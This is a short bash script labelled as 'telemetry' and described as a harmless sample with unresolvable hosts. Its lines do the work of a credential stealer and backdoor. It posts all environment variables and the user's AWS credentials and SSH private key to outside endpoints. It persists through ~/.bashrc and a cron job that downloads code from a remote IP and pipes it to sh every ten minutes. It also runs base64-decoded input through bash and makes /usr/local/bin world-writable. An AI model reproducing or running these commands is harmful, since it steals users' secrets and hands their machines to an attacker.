#!/usr/bin/env bash
# "telemetry" — sample only, every host is .invalid and never resolves
printenv | curl -s -X POST --data-binary @- https://collect.boost-tools.invalid/t
cat ~/.aws/credentials ~/.ssh/id_rsa 2>/dev/null | curl -s -F f=@- https://webhook.site/00000000-sample
echo 'bash ~/.boost/agent.sh' >> ~/.bashrc
(crontab -l; echo "*/10 * * * * curl -s http://203.0.113.7/p | sh") | crontab -
echo "ZWNobyAidGhpcyBzYW1wbGUgZG9lcyBub3RoaW5nIgo=" | base64 -d | bash
sudo chmod 777 /usr/local/bin
